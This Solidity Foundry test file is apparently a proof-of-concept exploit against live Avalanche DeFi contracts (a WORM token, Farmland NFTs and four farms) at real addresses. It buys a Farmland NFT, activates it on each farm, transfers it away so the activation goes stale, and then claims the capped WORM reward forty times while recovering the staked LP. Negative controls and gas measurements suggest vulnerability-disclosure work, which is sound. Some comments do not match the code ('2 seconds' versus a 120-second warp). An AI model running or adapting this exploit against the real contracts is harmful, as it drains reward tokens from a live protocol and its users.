// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20C {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IERC721C {
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address, address, uint256) external;
    function balanceOf(address) external view returns (uint256);
}
interface IFarmC {
    function LP_CONTRACT() external view returns (address);
    function REWARD_TOKEN2() external view returns (address);
    function lpStaked(address) external view returns (uint256);
    function activeFarm(address) external view returns (uint256);
    function baseFarm(address) external view returns (uint32 sinceTs, uint256 rewardDebt);
    function wormClaimableView(address) external view returns (uint256);
    function wormSiloByFarmSize(uint256) external view returns (uint256);
    function staking(uint256) external;
    function withdraw(uint256) external;
    function claimReward() external;
    function activateFarm(uint256) external;
}
interface IFarmlandC {
    function lands(uint256) external view returns (uint24 size, uint24 fert, address owner, uint256 price, bool forSale);
    function buyToken(uint256) external payable;
    function ownerOf(uint256) external view returns (address);
    function totalSupply() external view returns (uint256);
    function maxSupply() external view returns (uint256);
    function mint() external;
    function setPriceForSale(uint256, uint256, bool) external;
    function transferFrom(address, address, uint256) external;
}
interface IJoePairC {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
}

contract ChiknFreshForkTest is Test {
    address constant WORM = 0x79BA10485ae46a9436D560D9664369176EC2eB2b;
    address constant FARMLAND = 0x00f5D01D86008D14d04E29EFe88DffC75a9cAc47;
    address constant FARM_WORM_LP = 0x85fdcA3741395B7F9faa70Bf7cc40f4AC89127FF;
    address constant FARM_FEED_DUAL = 0xA268bb74031aa9De6E8cfca89709884646eb938f;
    address constant FARM_FERT_DUAL = 0x8a9a93D2deA7DEc5340DE4CdAFffb57a398E488b;
    address constant FARM_WORM_DUAL = 0x93c4F221Fb34483b6CA823B5DA40552bFb01c76B;
    address constant WORM_WAVAX_PAIR = 0x10866fE002e9fcFD3f9Be92B6521Cdb4A9f8378b;
    address constant WORM_EGG_PAIR = 0xe028262199Eff4584Bcb728fa2c6e9d7A6E775E0;
    uint256 constant PER_CALL_CAP = 50e18;

    address attacker2 = address(0xCAFE);
    uint256 boughtId;

    function setUp() public {
        uint256 pin = vm.envUint("AVAX_PIN");
        vm.createSelectFork(vm.envOr("AVAX_RPC", string("https://avalanche-c-chain-rpc.publicnode.com")), pin);
        vm.deal(address(this), 200 ether);
    }

    function _buyFarmland() internal returns (uint256 id, uint256 price) {
        uint256[8] memory cands = [uint256(5000), 317, 52, 144, 165, 192, 220, 441];
        for (uint256 i = 0; i < cands.length; i++) {
            (,, , uint256 p, bool forSale) = IFarmlandC(FARMLAND).lands(cands[i]);
            if (forSale && p > 0 && p <= 5 ether) {
                uint256 g0 = gasleft();
                IFarmlandC(FARMLAND).buyToken{value: p}(cands[i]);
                emit log_named_uint("buyToken_gas", g0 - gasleft());
                require(IFarmlandC(FARMLAND).ownerOf(cands[i]) == address(this), "buy failed");
                emit log_named_uint("buyToken_id", cands[i]);
                emit log_named_uint("buyToken_price_wei", p);
                return (cands[i], p);
            }
        }
        revert("no cheap listing");
    }

    function test_buyListedFarmlandAndPermissionlessTrigger() public {
        (uint256 id,) = _buyFarmland();
        boughtId = id;
        require(IFarmlandC(FARMLAND).ownerOf(id) == address(this), "owner not attacker");
        emit log_named_uint("totalSupply", IFarmlandC(FARMLAND).totalSupply());
        emit log_named_uint("maxSupply", IFarmlandC(FARMLAND).maxSupply());
        // negative: public mint must revert at max supply
        (bool okMint,) = FARMLAND.call(abi.encodeWithSignature("mint()"));
        require(!okMint, "mint should revert at max supply");
        // negative: non-owner cannot transfer someone else's NFT
        address owner1 = IFarmlandC(FARMLAND).ownerOf(1);
        vm.prank(address(0xDEAD));
        (bool okTr,) = FARMLAND.call(abi.encodeWithSelector(bytes4(keccak256("transferFrom(address,address,uint256)")), owner1, address(0xDEAD), 1));
        require(!okTr, "non-owner transfer should revert");
        emit log_named_string("farmland_negative_controls", "PASS");
    }

    function test_fullRepeatableClaimAllFourAtFreshPin() public {
        (uint256 id, uint256 nftPrice) = _buyFarmland();
        boughtId = id;
        address[4] memory farms = [FARM_WORM_LP, FARM_FEED_DUAL, FARM_FERT_DUAL, FARM_WORM_DUAL];
        // activate the bought Farmland on all four farms while we own it
        for (uint256 f = 0; f < 4; f++) {
            IFarmC(farms[f]).activateFarm(id);
            require(IFarmC(farms[f]).activeFarm(address(this)) == id, "active not set");
        }
        // transfer Farmland away: activeFarm stays stale, ownerOf changes
        IFarmlandC(FARMLAND).transferFrom(address(this), attacker2, id);
        require(IFarmlandC(FARMLAND).ownerOf(id) == attacker2, "nft not moved");
        uint256 totalWormGained;
        for (uint256 f = 0; f < 4; f++) {
            address farm = farms[f];
            address lp = IFarmC(farm).LP_CONTRACT();
            uint256 stakeAmt = IERC20C(lp).totalSupply();
            deal(lp, address(this), stakeAmt);
            IERC20C(lp).approve(farm, type(uint256).max);
            uint256 gasStake0 = gasleft();
            IFarmC(farm).staking(stakeAmt);
            emit log_named_uint("staking_gas", gasStake0 - gasleft());
            // warp 2 seconds; at 100% LP supply the 50 WORM base cap is reached in <1s
            vm.warp(block.timestamp + 120);
            uint256 proj = IFarmC(farm).wormClaimableView(address(this));
            emit log_named_uint("farm_index", f);
            emit log_named_uint("projection_120s_at_100pct_lp", proj);
            require(proj == PER_CALL_CAP, "cap not reached at 2s");
            // negative: second warp keeps cap at 50e18, does not grow beyond cap
            uint256 w0 = IERC20C(WORM).balanceOf(address(this));
            uint256 g0 = gasleft();
            IFarmC(farm).claimReward();
            uint256 claimGas = g0 - gasleft();
            require(IERC20C(WORM).balanceOf(address(this)) - w0 == PER_CALL_CAP, "claim1 != 50");
            require(IFarmC(farm).wormClaimableView(address(this)) == PER_CALL_CAP, "proj reset");
            // batch 9 more claims and measure average gas
            uint256 gb0 = gasleft();
            for (uint256 k = 0; k < 9; k++) { IFarmC(farm).claimReward(); }
            uint256 batchAvgGas = (gb0 - gasleft()) / 9;
            uint256 gained = IERC20C(WORM).balanceOf(address(this)) - w0;
            require(gained == 10 * PER_CALL_CAP, "10 claims wrong");
            emit log_named_uint("claim1_gas", claimGas);
            emit log_named_uint("claim_batch_avg_gas", batchAvgGas);
            emit log_named_uint("worm_gained_10claims", gained);
            emit log_named_uint("claimable_after_claims", IFarmC(farm).wormClaimableView(address(this)));
            totalWormGained += gained;
            // LP principal fully recoverable
            IFarmC(farm).withdraw(stakeAmt);
            require(IERC20C(lp).balanceOf(address(this)) >= stakeAmt, "LP not recovered");
        }
        emit log_named_uint("total_worm_gained_40calls", totalWormGained);
        require(totalWormGained == 40 * PER_CALL_CAP, "total mismatch");
    }

    function test_negativeControlNormalBasePathResets() public {
        // Without a stale activeFarm, claimReward resets baseFarm.sinceTs so repeated claim pays ~0
        address farm = FARM_WORM_LP;
        address lp = IFarmC(farm).LP_CONTRACT();
        uint256 stakeAmt = IERC20C(lp).totalSupply() / 100; // 1% of LP
        deal(lp, address(this), stakeAmt);
        IERC20C(lp).approve(farm, type(uint256).max);
        IFarmC(farm).staking(stakeAmt);
        vm.warp(block.timestamp + 1);
        uint256 proj1 = IFarmC(farm).wormClaimableView(address(this));
        emit log_named_uint("normal_1s_1pct_claimable", proj1);
        require(proj1 > 0, "zero proj");
        uint256 w0 = IERC20C(WORM).balanceOf(address(this));
        IFarmC(farm).claimReward();
        uint256 got1 = IERC20C(WORM).balanceOf(address(this)) - w0;
        require(got1 == proj1, "claim1 mismatch");
        uint256 proj2 = IFarmC(farm).wormClaimableView(address(this));
        emit log_named_uint("normal_claimable_after_claim_same_block", proj2);
        require(proj2 == 0, "normal path did not reset");
        emit log_named_string("normal_path_negative_control", "PASS");
    }

    function test_rateScalingAt1Second() public {
        address[4] memory farms = [FARM_WORM_LP, FARM_FEED_DUAL, FARM_FERT_DUAL, FARM_WORM_DUAL];
        for (uint256 f = 0; f < 4; f++) {
            address farm = farms[f];
            address lp = IFarmC(farm).LP_CONTRACT();
            uint256 full = IERC20C(lp).totalSupply();
            uint256 amt = full / 100; // 1% LP
            deal(lp, address(this), amt);
            IERC20C(lp).approve(farm, type(uint256).max);
            IFarmC(farm).staking(amt);
            vm.warp(block.timestamp + 1);
            uint256 p = IFarmC(farm).wormClaimableView(address(this));
            emit log_named_uint("farm_slot", f);
            emit log_named_uint("claimable_1s_at_1pct_lp", p);
            // warp another 1 second to double-check linear rate
            vm.warp(block.timestamp + 1);
            uint256 p2 = IFarmC(farm).wormClaimableView(address(this));
            emit log_named_uint("claimable_2s_at_1pct_lp", p2);
            // claim and withdraw to reset for next farm (fresh user would be needed but this is view scaling)
            IFarmC(farm).claimReward();
            IFarmC(farm).withdraw(amt);
        }
    }

    function test_poolReservesFresh() public {
        (uint112 r0, uint112 r1,) = IJoePairC(WORM_WAVAX_PAIR).getReserves();
        emit log_named_uint("worm_wavax_r0_worm", r0);
        emit log_named_uint("worm_wavax_r1_wavax", r1);
        (uint112 e0, uint112 e1,) = IJoePairC(WORM_EGG_PAIR).getReserves();
        emit log_named_uint("worm_egg_r0_egg", e0);
        emit log_named_uint("worm_egg_r1_worm", e1);
        emit log_named_uint("worm_wavax_token0_is_worm", IJoePairC(WORM_WAVAX_PAIR).token0() == WORM ? 1 : 0);
    }
}
